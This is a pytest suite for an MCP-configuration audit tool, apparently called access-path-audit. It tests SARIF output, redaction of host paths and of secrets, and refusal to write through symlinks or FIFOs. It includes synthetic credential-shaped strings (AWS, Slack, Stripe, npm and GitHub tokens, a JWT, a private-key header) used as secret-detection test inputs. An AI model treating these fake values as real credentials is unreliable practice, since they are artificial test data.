    code_h, out_h, err_h = run(["--mcp", str(hostile), "--today", TODAY, "--format", "sarif"])
    assert code_h == 4 and out_h == "" and token not in err_h

    # Clean config emits empty rules & results
    clean = write(tmp_path, "clean.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    code_c, out_c, _ = run(["--mcp", str(clean), "--today", TODAY, "--format", "sarif"])
    assert code_c == 0
    sarif_c = json.loads(out_c)
    assert sarif_c["runs"][0]["results"] == [] and sarif_c["runs"][0]["tool"]["driver"]["rules"] == []


def _v1_synthetic_secret_samples():
    return {
        "aws_access_key": "AK" + "IA" + "IOSFODNN7EXAMPLE",
        "slack_token": "xox" + "b-" + "1234567890-1234567890-abcdef",
        "api_key_sk": "sk" + "-" + "AbCdEfGhIjKlMnOpQrStUvWx",
        "google_api_key": "AI" + "za" + "0123456789abcdefghijklmnopqrstuvwxy",
        "stripe_key": "sk" + "_live_" + "0123456789abcdef0123",
        "npm_token": "npm" + "_" + "a1b2c3d4e5f6" * 3,
        "jwt": "eyJ" + "hbGciOiJIUzI1NiJ9" + "." + "eyJzdWIiOiIxMjM0In0" + "." + "signatureValueHere",
        "private_key_block": "-----BEGIN " + "RSA PRIVATE KEY-----",
        "bearer_literal": "Bearer " + "opaqueTokenValue123456",
        "url_userinfo": "https://" + "alice:supersecret@" + "svc.example.test/api",
    }


@pytest.mark.parametrize("expected_shape", [
    "aws_access_key", "slack_token", "api_key_sk", "google_api_key", "stripe_key",
    "npm_token", "jwt", "private_key_block", "bearer_literal", "url_userinfo",
])
def test_all_secret_shapes_detected_and_never_echoed_v1(tmp_path, expected_shape):
    sample = _v1_synthetic_secret_samples()[expected_shape]
    assert secrets.shape_class(sample) == expected_shape
    cfg = write(tmp_path, "s.json", {"mcpServers": {"srv": {"command": "node", "args": ["s.js"],
                                                              "env": {"CFG": sample}}}})
    for fmt in ("json", "markdown", "sarif"):
        code, out, err = run(["--mcp", str(cfg), "--today", TODAY, "--format", fmt])
        assert code == 0 and err == ""
        assert sample not in out


def test_scale_500_servers_deterministic_and_host_path_free_v1(tmp_path):
    projects = {}
    for p_idx in range(25):
        servers = {
            f"srv-{p_idx:02d}-{s_idx:02d}": {
                "command": "npx",
                "args": ["-y", f"@example/pkg-{s_idx}@1.0.{s_idx}" if s_idx % 2 == 0 else f"@example/pkg-{s_idx}@latest"],
            }
            for s_idx in range(20)
        }
        projects[f"/secret/host/path/project-{p_idx}"] = {"mcpServers": servers}
    cfg = write(tmp_path, "large.json", {"projects": projects})
    code1, out1, err1 = run(["--mcp", str(cfg), "--today", TODAY, "--format", "json"])
    code2, out2, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "json"])
    assert code1 == 0 and code2 == 0 and err1 == "" and out1 == out2
    assert "/secret/host/path" not in out1
    doc = json.loads(out1)
    assert doc["counts"]["access_paths"] == 500
    assert doc["counts"]["findings"] == 250
    code_s, out_s, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "sarif"])
    assert code_s == 0
    sarif = json.loads(out_s)
    rule_ids = {r["id"] for r in sarif["runs"][0]["tool"]["driver"]["rules"]}
    assert len(sarif["runs"][0]["results"]) == 250
    assert all(res["ruleId"] in rule_ids for res in sarif["runs"][0]["results"])
    assert all("/" not in res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
               for res in sarif["runs"][0]["results"])


def test_adoption_examples_exist_and_stay_url_free():
    adoption = Path(__file__).resolve().parents[1] / "examples" / "adoption.md"
    text = adoption.read_text(encoding="utf-8")
    assert "SARIF" in text and "pre-commit" in text and "docker run" in text
    # The name is not registered on a package index, so no example may install it by name.
    assert "pip install access-path-audit" not in text
    assert "pip install ./.access-path-audit" in text and "ref: FULL_40_CHARACTER_COMMIT_SHA" in text
    assert "http://" not in text and "https://" not in text


def test_sarif_uri_encodes_base_filename_and_preserves_display_label(tmp_path):
    d1, d2 = tmp_path / "one", tmp_path / "two"
    d1.mkdir()
    d2.mkdir()
    fname = "my 100% mcp.json"
    write(d1, fname, {"projects": {"/a/b": {"mcpServers": {"s1": {"command": "npx", "args": ["p@latest"]}}}}})
    write(d2, fname, {"mcpServers": {"s2": {"command": "npx", "args": ["q@latest"]}}})
    code, out, err = run(["--mcp", str(d1), "--mcp", str(d2), "--today", TODAY, "--format", "sarif"])
    assert code == 0 and err == ""
    results = json.loads(out)["runs"][0]["results"]
    by_id = {r["properties"]["id"]: r for r in results}
    assert by_id["s1"]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "my%20100%25%20mcp.json"
    assert by_id["s1"]["properties"]["sourceLabel"] == f"{fname}:project-1"
    assert by_id["s2"]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "my%20100%25%20mcp.json"
    assert by_id["s2"]["properties"]["sourceLabel"] == f"{fname}#2"


def test_output_refuses_symlink_fifo_and_preserves_mode(tmp_path):
    import os
    import stat

    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    # Existing 0o644 file keeps 0o644 mode after atomic overwrite
    target = tmp_path / "report.json"
    target.write_text("old", encoding="utf-8")
    os.chmod(target, 0o644)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(target)])[0] == 0
    assert stat.S_IMODE(target.stat().st_mode) == 0o644

    # New file is not forced to 0o600
    fresh = tmp_path / "fresh.json"
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(fresh)])[0] == 0
    assert stat.S_IMODE(fresh.stat().st_mode) & 0o444

    # Symlink refused cleanly
    real = tmp_path / "real.json"
    real.write_text("keep", encoding="utf-8")
    link = tmp_path / "link.json"
    link.symlink_to(real)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(link)])[0] == 3
    assert real.read_text(encoding="utf-8") == "keep"

    # FIFO refused cleanly
    fifo = tmp_path / "pipe.json"
    os.mkfifo(fifo)
    assert run(["--mcp", str(cfg), "--today", TODAY, "--output", str(fifo)])[0] == 3


def _sarif_results(argv):
    code, out, err = run([*argv, "--today", TODAY, "--format", "sarif"])
    assert code == 0 and err == ""
    return json.loads(out)


def test_sarif_has_every_property_github_code_scanning_requires(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {n: {"command": "npx", "args": ["p@latest"]} for n in ("a", "b")}})
    document = _sarif_results(["--mcp", str(cfg)])
    assert document["$schema"].endswith("sarif-2.1.0.json") and document["version"] == "2.1.0"
    for rule in document["runs"][0]["tool"]["driver"]["rules"]:
        assert rule["id"] and all(rule[key]["text"] for key in ("shortDescription", "fullDescription", "help"))
    results = document["runs"][0]["results"]
    for result in results:
        place = result["locations"][0]["physicalLocation"]
        assert result["message"]["text"] and place["artifactLocation"]["uri"]
        assert set(place["region"]) == {"startLine", "startColumn", "endLine", "endColumn"}
    prints = [result["partialFingerprints"]["accessPathFinding/v1"] for result in results]
    assert len(set(prints)) == len(prints) == 2


def test_sarif_keeps_a_relative_path_and_never_an_absolute_one(tmp_path, monkeypatch):
    (tmp_path / "sub").mkdir()
    write(tmp_path / "sub", "deep.json", {"projects": {"/x": {"mcpServers": {"s": {"command": "npx", "args": ["p@latest"]}}}}})
    monkeypatch.chdir(tmp_path / "sub")
    seen = {}
    for typed in ("../sub/deep.json", str(tmp_path / "sub" / "deep.json")):
        seen[typed] = _sarif_results(["--mcp", typed])
    monkeypatch.chdir(tmp_path)
    for typed in ("sub/deep.json", "sub", "./sub/deep.json"):
        seen[typed] = _sarif_results(["--mcp", typed])
    uris = {typed: d["runs"][0]["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for typed, d in seen.items()}
    assert set(uris.values()) == {"deep.json", "sub/deep.json"}
    assert all((uri == "sub/deep.json") == (not typed.startswith(("/", ".."))) for typed, uri in uris.items())


@pytest.mark.parametrize("name", ["cfg#2", "cfg:project-1", "NOTE#7"])
def test_sarif_uri_keeps_a_file_name_that_looks_like_a_label(tmp_path, name):
    from urllib.parse import unquote
    cfg = write(tmp_path, name, {"mcpServers": {"s": {"command": "npx", "args": ["p@latest"]}}})
    result = _sarif_results(["--mcp", str(cfg)])["runs"][0]["results"][0]
    assert unquote(result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]) == name


def test_sarif_path_that_holds_a_stored_credential_is_cut(tmp_path, monkeypatch):
    secret = "hunter" + "Two" + "9000"
    (tmp_path / secret).mkdir()
    write(tmp_path / secret, "c.json", {"mcpServers": {"s": {"command": "node", "args": ["s.js"], "env": {"DB_PASSWORD": secret}}}})
    monkeypatch.chdir(tmp_path)
    assert secret not in json.dumps(_sarif_results(["--mcp", f"{secret}/c.json"]))


@pytest.mark.parametrize("disguise", [lambda t: t.replace("_", "%5F"), lambda t: chr(ord(t[0]) + 0xFEE0) + t[1:]])
def test_a_disguised_token_shape_in_a_server_name_is_withheld(tmp_path, disguise):
    token = "gh" + "p_" + "abcdefghij" * 4
    cfg = write(tmp_path, "c.json", {"mcpServers": {disguise(token): {"command": "npx", "args": ["p@latest"]}}})
    for fmt in ("json", "markdown", "sarif"):
        code, out, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", fmt])
        assert code == 0 and "abcdefghij" not in out and "NAME_WITHHELD" in out
